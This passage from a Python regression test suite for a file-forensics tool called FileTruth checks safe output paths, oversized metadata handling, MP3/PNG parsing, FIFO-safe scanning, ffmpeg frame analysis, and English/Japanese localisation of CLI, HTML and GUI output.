    with open(os.path.join(skip_a, "a.txt"), "wb") as f:
        f.write(b"a")
    with open(os.path.join(skip_b, "a.txt"), "wb") as f:
        f.write(b"b")
    git_cfg = os.path.join(skip_a, ".git", "config")
    with open(git_cfg, "wb") as f:
        f.write(b"ORIGINAL-GIT-CONFIG")
    cp = run("--compare-tree", skip_a, skip_b, "--tree-html", git_cfg)
    check(cp.returncode == 3 and open(git_cfg, "rb").read() == b"ORIGINAL-GIT-CONFIG",
          "文件夹对比 --tree-html 不能覆盖输入目录内 .git/config", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    cp = run("--html", git_cfg, skip_a)
    check(cp.returncode == 3 and open(git_cfg, "rb").read() == b"ORIGINAL-GIT-CONFIG",
          "普通扫描 --html 不能覆盖输入目录内 .git/config", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    cp = run("--make-manifest", skip_a, "-o", git_cfg)
    check(cp.returncode == 3 and open(git_cfg, "rb").read() == b"ORIGINAL-GIT-CONFIG",
          "--make-manifest 不能覆盖输入目录内被跳过的 .git/config", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    # 大 core.xml 标题的 docx 不再导致自产 .ftcase 无法复验
    big_docx = os.path.join(tmpdir, "big_core.docx")
    with _zipfile.ZipFile(big_docx, "w", _zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("docProps/core.xml", '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>' + ("A" * 2600000) + '</dc:title><dc:creator>me</dc:creator></cp:coreProperties>')
    rep = analyze_file(big_docx)
    _title_len = max((len(v) for k, v in rep.facts if k == "文档标题"), default=0)
    big_case = os.path.join(tmpdir, "big_core.ftcase")
    _case_info = _fcase.create_case(big_docx, big_case)
    _case_res = _fcase.verify_case(big_case)
    check(_title_len == 500 and _case_res["valid"] and os.path.getsize(big_case) < 2 * 1024 * 1024,
          "超大 Office 标题被截断且自产 .ftcase 可复验通过", f"title_len={_title_len} valid={_case_res['valid']} errors={_case_res['errors'][:2]}")
    _guard_txt = os.path.join(tmpdir, "guard.txt")
    with open(_guard_txt, "wb") as f:
        f.write(b"x")
    _orig_an = _fcase.analyze_file
    def _huge_rep(_p):
        r = _FReport(path=_guard_txt)
        r.kind = "text"
        r.facts.append(("huge", "B" * (3 * 1024 * 1024)))
        return r
    _fcase.analyze_file = _huge_rep
    try:
        _guard_out = os.path.join(tmpdir, "guard.ftcase")
        _guard_raised = False
        try:
            _fcase.create_case(_guard_txt, _guard_out)
        except _fcase.CaseError:
            _guard_raised = True
        check(_guard_raised and not os.path.exists(_guard_out), "create_case 对超限报告明确拒绝而非产出不可复验包")
    finally:
        _fcase.analyze_file = _orig_an
    # MP3 ID3v2 扩展头
    _mp3_raw = open(os.path.join(SAMPLES, "audio_ok.mp3"), "rb").read()
    _id3_size = ((_mp3_raw[6] & 0x7F) << 21) | ((_mp3_raw[7] & 0x7F) << 14) | ((_mp3_raw[8] & 0x7F) << 7) | (_mp3_raw[9] & 0x7F)
    _mp3_audio = _mp3_raw[10 + _id3_size:]
    def _synchsafe4(v):
        return bytes([(v >> 21) & 0x7F, (v >> 14) & 0x7F, (v >> 7) & 0x7F, v & 0x7F])
    _tssE_payload = b"\x00LAME3.100"
    _tssE = b"TSSE" + _st3.pack(">I", len(_tssE_payload)) + b"\x00\x00" + _tssE_payload
    _ext_hdr = _st3.pack(">IHI", 6, 0, 0)
    _id3_body = _ext_hdr + _tssE
    _ext_mp3 = os.path.join(tmpdir, "ext_id3.mp3")
    with open(_ext_mp3, "wb") as f:
        f.write(b"ID3\x03\x00\x40" + _synchsafe4(len(_id3_body)) + _id3_body + _mp3_audio)
    rep = analyze_file(_ext_mp3)
    _tssE_fact = [v for k, v in rep.facts if "TSSE" in k]
    check(rep.kind == "mp3" and any("LAME3.100" in v for v in _tssE_fact) and "未找到编码软件标签" not in titles(rep),
          "ID3v2 扩展头正确跳过并解析 TSSE 标签", f"{rep.kind} facts={_tssE_fact} titles={titles(rep)}")
    # PNG 压缩 iTXt
    from PIL import Image as _PILImage
    _buf = _io.BytesIO()
    _PILImage.new("RGB", (16, 16), (12, 34, 56)).save(_buf, "PNG")
    _base_png = _buf.getvalue()
    def _with_itxt(png_bytes, key, text, compressed):
        if compressed:
            payload = key + b"\x00" + b"\x01\x00\x00\x00" + _zlib.compress(text)
        else:
            payload = key + b"\x00" + b"\x00\x00\x00\x00" + text
        chunk = _st3.pack(">I", len(payload)) + b"iTXt" + payload + _st3.pack(">I", _zlib.crc32(b"iTXt" + payload) & 0xFFFFFFFF)
        pos = png_bytes.rfind(b"\x00\x00\x00\x00IEND")
        return png_bytes[:pos] + chunk + png_bytes[pos:]
    _itxt_ok = True
    _itxt_detail = []
    for _comp in (False, True):
        _ip = os.path.join(tmpdir, ("itxt_comp" if _comp else "itxt_plain") + ".png")
        with open(_ip, "wb") as f:
            f.write(_with_itxt(_base_png, b"parameters", b"steps: 20, prompt: sunset", _comp))
        _ir = analyze_file(_ip)
        _iv = [v for k, v in _ir.facts if "parameters" in k]
        _itxt_detail.append((_comp, _iv, _ir.verdict))
        if not _iv or _iv[0] != "steps: 20, prompt: sunset" or "\ufffd" in _iv[0] or _ir.verdict != "warn":
            _itxt_ok = False
    check(_itxt_ok, "PNG 未压缩/压缩 iTXt 文本均正确解析且保留 AI 关键字告警", str(_itxt_detail))
    # 非 UTF-8 文件名生成/校验清单与扫描输出
    if os.name != "nt":
        _nf_bytes = os.path.join(os.fsencode(tmpdir), b"ft_nonutf8")
        os.makedirs(_nf_bytes)
        with open(_nf_bytes + b"/bad_\xff.txt", "wb") as f:
            f.write(b"abc")
        _nf_str = os.fsdecode(_nf_bytes)
        _nf_ok = True
        _nf_detail = []
        for _fmt, _ext in (("sha256sum", "txt"), ("csv", "csv")):
            _mp = os.path.join(tmpdir, "nf_sums." + _ext)
            _mi = _fbatch.make_manifest(_nf_str, _mp, _fmt)
            _mv = _fbatch.verify_manifest(_mp, base_dir=_nf_str)
            _cpv = run("--verify", _mp, "--base", _nf_str)
            _nf_detail.append((_fmt, _mi["count"], _mv["summary"], _cpv.returncode))
            if _mi["count"] != 1 or _mv["summary"].get("ok") != 1 or _cpv.returncode != 0:
                _nf_ok = False
        _cps = run("--json", _nf_str)
        try:
            _sc_ok = _cps.returncode == 0 and len(json.loads(_cps.stdout.decode("utf-8"))) == 1
        except Exception:
            _sc_ok = False
        _cpt = run(_nf_str)
        check(_nf_ok and _sc_ok and _cpt.returncode == 0,
              "非 UTF-8 文件名可生成/校验清单，CLI 扫描与 JSON 输出不崩溃", f"{_nf_detail} scan_rc={_cps.returncode} text_rc={_cpt.returncode} err={_cps.stderr[:120]!r}")
    # FIFO / 命名管道不阻塞扫描
    if hasattr(os, "mkfifo") and os.name != "nt":
        _fifo_dir = os.path.join(tmpdir, "ft_fifo")
        os.makedirs(_fifo_dir)
        with open(os.path.join(_fifo_dir, "a.txt"), "wb") as f:
            f.write(b"hello")
        os.mkfifo(os.path.join(_fifo_dir, "pipe"))
        _fifo_ok = False
        _fifo_detail = ""
        try:
            _cpf = subprocess.run([PY, "-m", "filetruth", "--json", _fifo_dir], cwd=ROOT, capture_output=True, env=env, timeout=8)
            _fifo_arr = json.loads(_cpf.stdout.decode("utf-8"))
            _fifo_ok = _cpf.returncode == 0 and len(_fifo_arr) == 1 and _fifo_arr[0]["path"].endswith("a.txt")
            _fifo_detail = f"rc={_cpf.returncode} n={len(_fifo_arr)}"
        except Exception as _fe:
            _fifo_detail = f"{type(_fe).__name__}: {_fe}"
        check(_fifo_ok, "目录含 FIFO 命名管道时扫描正常完成且不阻塞", _fifo_detail)

    # --- ffmpeg 视频帧级分析 ---
    _frzlog = ("[freezedetect @ 0x1] lavfi.freezedetect.freeze_start: 2\n"
               "[freezedetect @ 0x1] lavfi.freezedetect.freeze_duration: 2\n"
               "[freezedetect @ 0x1] lavfi.freezedetect.freeze_end: 4\n"
               "[freezedetect @ 0x1] lavfi.freezedetect.freeze_start: 5\n"
               "[freezedetect @ 0x1] lavfi.freezedetect.freeze_end: 6.5\n")
    check(_vf._parse_freezes(_frzlog) == [(2.0, 4.0), (5.0, 6.5)],
          "freezedetect 分行日志解析出冻结起止区间", str(_vf._parse_freezes(_frzlog)))
    check(_vf._parse_freezes("lavfi.freezedetect.freeze_start: 2 freeze_end: 4") == [(2.0, 4.0)],
          "freezedetect 单行日志仍可解析", str(_vf._parse_freezes("lavfi.freezedetect.freeze_start: 2 freeze_end: 4")))
    rep = analyze_file(os.path.join(SAMPLES, "video_ok.mp4"))
    check(rep.video_frames is not None and "available" in rep.video_frames, "视频报告带 video_frames 字段", str(rep.video_frames))
    orig_find_ff = _vf.find_ffmpeg
    _vf.find_ffmpeg = lambda: None
    try:
        rep = analyze_file(os.path.join(SAMPLES, "video_ok.mp4"))
        check(rep.verdict == "clean" and rep.video_frames and rep.video_frames.get("available") is False and "未检测到 ffmpeg" in titles(rep),
              "无 ffmpeg 时自动回退容器分析且不误判（仅 info）", f"verdict={rep.verdict} vf={rep.video_frames} {titles(rep)}")
    finally:
        _vf.find_ffmpeg = orig_find_ff
    ffmpeg_exe = _vf.find_ffmpeg()
    if ffmpeg_exe:
        real_mp4 = os.path.join(tmpdir, "real_video.mp4")
        try:
            subprocess.run([ffmpeg_exe, "-y", "-v", "error", "-f", "lavfi", "-i", "testsrc=duration=1:size=160x120:rate=10",
                            "-pix_fmt", "yuv420p", real_mp4], capture_output=True, timeout=40)
        except Exception:
            pass
        if os.path.isfile(real_mp4) and os.path.getsize(real_mp4) > 0:
            rep = analyze_file(real_mp4)
            fact_keys = [k for k, v in rep.facts]
            check(rep.video_frames.get("available") and rep.video_frames.get("decoded") and "ffmpeg 帧级分析" in fact_keys,
                  "ffmpeg 可用时执行场景/黑场/冻结帧级分析", f"{rep.video_frames} facts={fact_keys} {titles(rep)}")
            thumbs = _vf.export_video_thumbnails(real_mp4, os.path.join(tmpdir, "vthumbs_direct"))
            check(len(thumbs) >= 1 and all(os.path.isfile(t["path"]) and t["size"] > 0 for t in thumbs),
                  "export_video_thumbnails 导出有效缩略图", str(thumbs))
            _keep_dir = os.path.join(tmpdir, "vthumbs_keep")
            os.makedirs(_keep_dir, exist_ok=True)
            _sentinel = os.path.join(_keep_dir, "real_video_frame_01_0.50s.jpg")
            with open(_sentinel, "wb") as f:
                f.write(b"KEEP-VIDEO-FRAME")
            _kept = _vf.export_video_thumbnails(real_mp4, _keep_dir, times=[0.5])
            check(open(_sentinel, "rb").read() == b"KEEP-VIDEO-FRAME" and len(_kept) == 1
                  and os.path.basename(_kept[0]["path"]) == "real_video_frame_01_0.50s_1.jpg" and os.path.isfile(_kept[0]["path"]),
                  "视频帧缩略图不覆盖已有同名文件，自动换名导出", f"kept={_kept} files={os.listdir(_keep_dir)}")
            cp = run("--video-frames", os.path.join(tmpdir, "vthumbs_cli"), real_mp4)
            vdir_cli = os.path.join(tmpdir, "vthumbs_cli")
            jpgs = [fn for fn in os.listdir(vdir_cli)] if os.path.isdir(vdir_cli) else []
            check(cp.returncode == 0 and len(jpgs) >= 1 and "视频帧缩略图已保存" in cp.stderr.decode("utf-8", "replace"),
                  "CLI --video-frames 导出视频帧缩略图", f"rc={cp.returncode} files={jpgs[:3]} err={cp.stderr[:200]!r}")
        else:
            check(True, "ffmpeg 测试视频生成失败，跳过真实帧导出检查")
        freeze_mp4 = os.path.join(tmpdir, "freeze_video.mp4")
        try:
            subprocess.run([ffmpeg_exe, "-y", "-v", "error",
                            "-f", "lavfi", "-i", "testsrc=duration=1:size=160x120:rate=10",
                            "-f", "lavfi", "-i", "color=c=blue:duration=2:size=160x120:rate=10",
                            "-f", "lavfi", "-i", "testsrc=duration=1:size=160x120:rate=10",
                            "-filter_complex", "[0:v][1:v][2:v]concat=n=3:v=1:a=0[v]", "-map", "[v]",
                            "-pix_fmt", "yuv420p", freeze_mp4], capture_output=True, timeout=40)
        except Exception:
            pass
        if os.path.isfile(freeze_mp4) and os.path.getsize(freeze_mp4) > 0:
            rep = analyze_file(freeze_mp4)
            _franges = (rep.video_frames or {}).get("freezes") or []
            _fok = False
            for _a, _b in _franges:
                try:
                    if float(_a) < 3.0 and float(_b) > 1.0:
                        _fok = True
                except Exception:
                    pass
            check(_fok and "检测到静止/冻结画面片段" in titles(rep),
                  "真实静态段视频能检出非空冻结区间与冻结提示",
                  f"vf={rep.video_frames} titles={titles(rep)}")
        else:
            check(True, "ffmpeg 静止测试视频生成失败，跳过冻结区间检查")
    else:
        check(True, "当前环境无 ffmpeg，跳过真实帧级分析与缩略图导出检查")
    cp = run("--video-frames", os.path.join(tmpdir, "vthumbs_bad"), os.path.join(SAMPLES, "video_ok.mp4"))
    if ffmpeg_exe:
        check(cp.returncode == 3, "CLI --video-frames 合成不可解码 MP4 -> rc 3 并说明原因", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    else:
        check(cp.returncode == 3, "CLI --video-frames 无 ffmpeg -> rc 3", f"rc={cp.returncode}")

    print("== 国际化与首次启动语言选择 ==")
    from filetruth import i18n

    def has_cjk(text):
        return any("\u4e00" <= ch <= "\u9fff" or "\u3000" <= ch <= "\u303f" or "\uff00" <= ch <= "\uffef" for ch in text)

    cfg_en = os.path.join(tmpdir, "cfg_default")
    env_i18n = dict(env)
    env_i18n.pop("FILETRUTH_LANG", None)
    env_i18n["FILETRUTH_CONFIG_DIR"] = cfg_en

    def run_i18n(extra_env, *args):
        return subprocess.run([PY, "-m", "filetruth", *args], cwd=ROOT, capture_output=True, env=extra_env, timeout=120)

    cp = run_i18n(env_i18n, os.path.join("samples", "clean.png"))
    out = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "No obvious signs of tampering" in out and not has_cjk(out),
          "未配置语言时默认英文输出", f"rc={cp.returncode} out={out[:200]!r}")

    cp = run_i18n(env_i18n, "--expect", sha, os.path.join("samples", "clean.png"))
    out = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "Hash match (SHA256)" in out and not has_cjk(out),
          "英文哈希核对文案", f"out={out[:200]!r}")
    cp = run_i18n(env_i18n, "--expect", "0" * 64, os.path.join("samples", "clean.png"))
    out = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 2 and "Hash mismatch (SHA256)" in out and not has_cjk(out),
          "英文哈希不一致文案", f"out={out[:200]!r}")

    en_html = os.path.join(tmpdir, "en_report.html")
    en_csv = os.path.join(tmpdir, "en_report.csv")
    cp = run_i18n(env_i18n, "--html", en_html, "--csv", en_csv, os.path.join("samples", "clean.png"), os.path.join("samples", "fake.jpg"))
    check(cp.returncode == 2 and os.path.isfile(en_html) and os.path.isfile(en_csv), "英文模式导出 HTML/CSV", f"rc={cp.returncode}")
    if os.path.isfile(en_html) and os.path.isfile(en_csv):
        with open(en_html, encoding="utf-8") as f:
            htxt = f.read()
        with open(en_csv, encoding="utf-8-sig") as f:
            ctxt = f.read()
        check("FileTruth Scan Report" in htxt and "Clean" in htxt and "High risk" in htxt and not has_cjk(htxt),
              "英文 HTML 报告无中文残留")
        check(ctxt.splitlines()[0].startswith("File name,Path,Size (bytes),Type,Verdict") and not has_cjk(ctxt),
              "英文 CSV 表头与内容")

    cp = run_i18n(env_i18n, "--lang", "ja", os.path.join("samples", "clean.png"))
    out = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "明確な改ざんの痕跡はありません" in out and "判定:" in out,
          "日文输出（--lang ja 临时覆盖）", f"rc={cp.returncode} out={out[:200]!r}")
    cp = run_i18n(env_i18n, "--lang", "ja", os.path.join("samples", "fake.jpg"))
    out = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 2 and "高リスク：改ざんまたは偽装の疑い" in out and "判定:" in out,
          "日文危险结论文案", f"out={out[:200]!r}")

    cp = run_i18n(env_i18n, "--set-lang", "ja")
    cfg_file = os.path.join(cfg_en, "config.json")
    saved_ok = False
    try:
        with open(cfg_file, encoding="utf-8") as f:
            saved_ok = json.load(f).get("language") == "ja"
    except Exception:
        pass
    check(cp.returncode == 0 and saved_ok, "--set-lang ja 持久化到配置文件")
    cp = run_i18n(env_i18n, os.path.join("samples", "clean.png"))
    check("明確な改ざんの痕跡はありません" in cp.stdout.decode("utf-8", "replace"),
          "持久化后无参数启动使用日文")
    env_override = dict(env_i18n)
    env_override["FILETRUTH_LANG"] = "en"
    cp = run_i18n(env_override, os.path.join("samples", "clean.png"))
    check("No obvious signs of tampering" in cp.stdout.decode("utf-8", "replace"),
          "FILETRUTH_LANG 可临时覆盖配置")
    with open(cfg_file, encoding="utf-8") as f:
        check(json.load(f).get("language") == "ja", "临时覆盖不修改配置文件")
    cp = run_i18n(env_i18n, "--lang", "fr", os.path.join("samples", "clean.png"))
    check(cp.returncode == 3, "--lang 不支持的语言 -> rc 3")
    cp = run_i18n(env_i18n, "--set-lang", "fr")
    with open(cfg_file, encoding="utf-8") as f:
        still_ja = json.load(f).get("language") == "ja"
    check(cp.returncode == 3 and still_ja, "--set-lang 不支持的语言不写配置")

    cfg_first = os.path.join(tmpdir, "cfg_first")
    cfg_first2 = os.path.join(tmpdir, "cfg_first2")
    saved_lang_env = os.environ.pop("FILETRUTH_LANG", None)
    saved_cfg_env = os.environ.get("FILETRUTH_CONFIG_DIR")
    saved_current = i18n._current
    try:
        os.environ["FILETRUTH_CONFIG_DIR"] = cfg_first
        i18n._current = None
        called = []
        res = i18n.first_run_setup(lambda: (called.append(1), "ja")[1])
        with open(os.path.join(cfg_first, "config.json"), encoding="utf-8") as f:
            saved = json.load(f).get("language")
        check(res == "ja" and saved == "ja" and len(called) == 1,
              "首次启动调用语言选择并保存结果")
        i18n._current = None
        prompted = []

        def should_not_prompt():
            prompted.append(1)
            return "en"

        res2 = i18n.first_run_setup(should_not_prompt)
        check(res2 == "ja" and not prompted, "已有语言配置时不再弹出选择")
        os.environ["FILETRUTH_CONFIG_DIR"] = cfg_first2
        i18n._current = None
        res3 = i18n.first_run_setup(lambda: "fr")
        with open(os.path.join(cfg_first2, "config.json"), encoding="utf-8") as f:
            saved3 = json.load(f).get("language")
        check(res3 == "en" and saved3 == "en", "非支持语言选择回退为英文")
    finally:
        if saved_cfg_env is None:
            os.environ.pop("FILETRUTH_CONFIG_DIR", None)
        else:
            os.environ["FILETRUTH_CONFIG_DIR"] = saved_cfg_env
        if saved_lang_env is not None:
            os.environ["FILETRUTH_LANG"] = saved_lang_env
        i18n._current = "zh"

    cfg_flow = os.path.join(tmpdir, "cfg_flow")
    env_flow = dict(env)
    env_flow.pop("FILETRUTH_LANG", None)
    env_flow["FILETRUTH_CONFIG_DIR"] = cfg_flow
    flow_code = (
        "import sys, types\n"
        "sys.path.insert(0, " + repr(ROOT) + ")\n"
        "from filetruth import i18n\n"
        "i18n.ask_language_choice = lambda: 'ja'\n"
        "seen = {}\n"
        "fake = types.ModuleType('filetruth.gui')\n"
        "fake.main = lambda paths=None: (seen.setdefault('lang', i18n.get_language()), 0)[1]\n"
        "sys.modules['filetruth.gui'] = fake\n"
        "import filetruth.__main__ as entry\n"
        "sys.argv = ['filetruth']\n"
        "rc = entry.run()\n"
        "print('FLOW', rc, i18n.get_language(), seen.get('lang'))\n"
    )
    cp = subprocess.run([PY, "-c", flow_code], cwd=ROOT, capture_output=True, env=env_flow, timeout=120)
    flow_out = cp.stdout.decode("utf-8", "replace")
    flow_cfg_ok = False
    try:
        with open(os.path.join(cfg_flow, "config.json"), encoding="utf-8") as f:
            flow_cfg_ok = json.load(f).get("language") == "ja"
    except Exception:
        pass
    check("FLOW 0 ja ja" in flow_out and flow_cfg_ok,
          "首次启动先选语言再加载 GUI（中/英/日）", f"out={flow_out!r} err={cp.stderr.decode('utf-8','replace')[:300]!r}")

    cfg_gui_en = os.path.join(tmpdir, "cfg_gui_en")
    os.makedirs(cfg_gui_en, exist_ok=True)
    with open(os.path.join(cfg_gui_en, "config.json"), "w", encoding="utf-8") as f:
        json.dump({"language": "en"}, f)
    env_gui_en = dict(env)
    env_gui_en.pop("FILETRUTH_LANG", None)
    env_gui_en["FILETRUTH_CONFIG_DIR"] = cfg_gui_en
    gui_code = (
        "import sys, tkinter as tk\n"
        "sys.path.insert(0, " + repr(ROOT) + ")\n"
        "from filetruth import gui\n"
        "root = tk.Tk(); root.withdraw()\n"
        "app = gui.App(root); root.update()\n"
        "print('BTN=' + app.btn_open.cget('text'))\n"
        "print('BTN_HEAT=' + app.btn_heat.cget('text'))\n"
        "print('BTN_PASTE=' + app.btn_paste.cget('text'))\n"
        "print('BTN_TREE=' + app.btn_tree.cget('text'))\n"
        "print('BTN_HIST=' + app.btn_history.cget('text'))\n"
        "print('BTN_MANIFEST=' + app.btn_manifest_gen.cget('text'))\n"
        "print('BTN_TIMELINE=' + app.btn_timeline.cget('text'))\n"
        "print('BTN_CASEMAKE=' + app.btn_case_make.cget('text'))\n"
        "print('BTN_CASEVERIFY=' + app.btn_case_verify.cget('text'))\n"
        "print('BTN_VFRAMES=' + app.btn_vframes.cget('text'))\n"
        "print('TITLE=' + root.title())\n"
        "root.destroy()\n"
    )
    cp = subprocess.run([PY, "-c", gui_code], cwd=ROOT, capture_output=True, env=env_gui_en, timeout=120)
    gout = cp.stdout.decode("utf-8", "replace")
    check("BTN=Choose files…" in gout and "TITLE=File Authenticity Check · FileTruth" in gout
          and "BTN_HEAT=Screenshot heatmap..." in gout and "BTN_PASTE=Paste screenshot" in gout
          and "BTN_TREE=Folder compare..." in gout and "BTN_HIST=History ledger..." in gout
          and "BTN_MANIFEST=Generate manifest..." in gout and "BTN_TIMELINE=File timeline..." in gout
          and "BTN_CASEMAKE=Create case package..." in gout and "BTN_CASEVERIFY=Verify case..." in gout
          and "BTN_VFRAMES=Video frames..." in gout,
          "英文 GUI 按钮（含新增按钮）与窗口标题", f"out={gout!r} err={cp.stderr.decode('utf-8','replace')[:300]!r}")

    print("== 新功能国际化与翻译覆盖 ==")
    import ast as _ast
    import glob as _glob
    from filetruth.translations_en import EN as _EN
    from filetruth.translations_ja import JA as _JA
    _trkeys = set()
    for fp in sorted(_glob.glob(os.path.join(ROOT, "filetruth", "*.py"))):
        bn = os.path.basename(fp)
        if bn in ("__init__.py", "__main__.py", "i18n.py", "translations_en.py", "translations_ja.py"):
            continue
        _tree = _ast.parse(open(fp, encoding="utf-8").read())
        for _node in _ast.walk(_tree):
            if isinstance(_node, _ast.Call) and isinstance(_node.func, _ast.Name) and _node.func.id == "tr" and _node.args:
                _a = _node.args[0]
                if isinstance(_a, _ast.Constant) and isinstance(_a.value, str):
                    _trkeys.add(_a.value)
    _miss_en = sorted(_trkeys - set(_EN))
    _miss_ja = sorted(_trkeys - set(_JA))
    _bad_en = [k for k, v in _EN.items() if k in _trkeys and has_cjk(v)]
    check(len(_miss_en) == 0 and len(_miss_ja) == 0 and len(_bad_en) == 0 and len(_trkeys) >= 751,
          "三语翻译覆盖全部 tr() 文案且英文表无中文残留",
          f"keys={len(_trkeys)} en={len(_EN)} ja={len(_JA)} miss_en={_miss_en[:5]} miss_ja={_miss_ja[:5]} bad_en={_bad_en[:5]}")

    env_i18n_en = dict(env_i18n)
    env_i18n_en["FILETRUTH_LANG"] = "en"
    cp = run_i18n(env_i18n_en, os.path.join("samples", "video_edited.mp4"))
    vout = cp.stdout.decode("utf-8", "replace")
    verr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 1 and "Extra data appended after the MP4" in vout and "time reversal" in vout
          and "Creation time (mvhd)" in vout and not has_cjk(vout) and not has_cjk(verr),
          "英文输出：MP4 取证（末尾附加/时间倒挂/元数据）", f"rc={cp.returncode} out={vout[:400]!r} err={verr[:200]!r}")
    cp = run_i18n(env_i18n_en, os.path.join("samples", "splice_screenshot.jpg"))
    sout = cp.stdout.decode("utf-8", "replace")
    serr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 1 and "Local compression characteristics differ" in sout and "screenshot" in sout.lower()
          and not has_cjk(sout) and not has_cjk(serr),
          "英文输出：截图鉴伪/热力图线索", f"rc={cp.returncode} out={sout[:400]!r}")
    hm_en = os.path.join(tmpdir, "cli_heat_en.png")
    cp = run_i18n(env_i18n_en, "--heatmap", hm_en, os.path.join("samples", "splice_screenshot.jpg"))
    sout = cp.stdout.decode("utf-8", "replace")
    serr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 1 and os.path.isfile(hm_en) and "Heatmap saved:" in serr and not has_cjk(sout) and not has_cjk(serr),
          "英文输出：CLI --heatmap", f"rc={cp.returncode} err={serr[:200]!r}")
    tree_en_html = os.path.join(tmpdir, "tree_en.html")
    cp = run_i18n(env_i18n_en, "--compare-tree", ta, tb, "--tree-html", tree_en_html)
    tout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "modified 1" in tout and "only in A 1" in tout and "only in B 1" in tout and not has_cjk(tout),
          "英文输出：文件夹对比", f"rc={cp.returncode} out={tout[:300]!r}")
    with open(tree_en_html, encoding="utf-8") as f:
        ten = f.read()
    check('lang="en"' in ten and "Folder Comparison Report" in ten and "modified.txt" in ten and not has_cjk(ten),
          "英文 HTML：文件夹对比报告无中文残留", ten[:300])
    env_i18n_empty = dict(env_i18n_en)
    env_i18n_empty["FILETRUTH_CONFIG_DIR"] = os.path.join(tmpdir, "cfg_en_empty_hist")
    cp = run_i18n(env_i18n_empty, "--history", "list")
    hout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "No scan records in the ledger yet" in hout and not has_cjk(hout),
          "英文输出：历史台账空列表", f"rc={cp.returncode} out={hout[:200]!r}")
    cp = run_i18n(env_i18n_en, "--make-manifest", mdir2, "-o", os.path.join(tmpdir, "en_manifest.txt"))
    mout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "Checksum manifest generated" in mout and not has_cjk(mout),
          "英文输出：CLI --make-manifest", f"rc={cp.returncode} out={mout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run_i18n(env_i18n_en, "--verify", os.path.join(tmpdir, "en_manifest.txt"), "--base", mdir2)
    vout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "[OK]" in vout and not has_cjk(vout),
          "英文输出：CLI --verify 生成清单", f"rc={cp.returncode} out={vout[:200]!r} err={cp.stderr[:200]!r}")
    en_tl_html = os.path.join(tmpdir, "timeline_en.html")
    cp = run_i18n(env_i18n_en, rev_pdf, "--html", en_tl_html)
    tout = cp.stdout.decode("utf-8", "replace")
    terr = cp.stderr.decode("utf-8", "replace")
    with open(en_tl_html, encoding="utf-8") as f:
        then = f.read()
    check(cp.returncode == 1 and "Modified time is earlier than created time" in tout and "File timeline" in tout
          and "Modified time is earlier than created time" in then and not has_cjk(tout) and not has_cjk(terr) and not has_cjk(then),
          "英文输出：时间线与 HTML 报告无中文残留", f"rc={cp.returncode} out={tout[:200]!r}")
    en_maps = os.path.join(tmpdir, "maps_en")
    cp = run_i18n(env_i18n_en, "--forensic-maps", en_maps, os.path.join("samples", "splice_screenshot.jpg"))
    fout = cp.stdout.decode("utf-8", "replace")
    ferr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 1 and os.path.isfile(os.path.join(en_maps, "ela.png")) and not has_cjk(fout) and not has_cjk(ferr),
          "英文输出：CLI --forensic-maps", f"rc={cp.returncode} err={ferr[:200]!r}")
    en_case = os.path.join(tmpdir, "en_case.ftcase")
    cp = run_i18n(env_i18n_en, "--case-create", os.path.join("samples", "splice_screenshot.jpg"), "-o", en_case)
    cout = cp.stdout.decode("utf-8", "replace")
    with _zipfile.ZipFile(en_case) as _zf:
        en_case_html = _zf.read("report.html").decode("utf-8")
        en_case_json = _zf.read("report.json").decode("utf-8")
    check(cp.returncode == 0 and "Case package created" in cout and not has_cjk(cout)
          and not has_cjk(en_case_html) and not has_cjk(en_case_json),
          "英文输出：证据包报告无中文残留", f"rc={cp.returncode} out={cout[:200]!r}")
    cp = run_i18n(env_i18n_en, os.path.join(tmpdir, "risky", "bad.html"))
    rout = cp.stdout.decode("utf-8", "replace")
    rerr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 2 and "Web page contains high-risk form submission" in rout
          and not has_cjk(rout) and not has_cjk(rerr),
          "英文输出：高风险 HTML/脚本体检", f"rc={cp.returncode} out={rout[:200]!r}")
    cp = run_i18n(env_i18n_en, os.path.join(tmpdir, "risky", "evil.iso"))
    iout = cp.stdout.decode("utf-8", "replace")
    ierr = cp.stderr.decode("utf-8", "replace")
    check(cp.returncode == 1 and "EVIL.EXE" in iout and not has_cjk(iout) and not has_cjk(ierr),
          "英文输出：ISO 镜像内可执行文件提示", f"rc={cp.returncode} out={iout[:200]!r}")
    cp = run_i18n(env_i18n, "--lang", "ja", os.path.join("samples", "video_ok.mp4"))
    jout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "ストリーミング最適化済み" in jout, "日文输出：MP4 取证标签", f"rc={cp.returncode} out={jout[:300]!r}")

    print("== 深度审计缺陷回归 ==")
    import io as _io
    import struct as _struct
    import time as _time_mod
    import zlib as _zlib
    import zipfile as _zf_mod
    from filetruth import magic as _magic
    from filetruth import pe_check as _pe_mod
    dreg = os.path.join(tmpdir, "deep_reg")
    os.makedirs(dreg, exist_ok=True)

    def wrb(path, data):
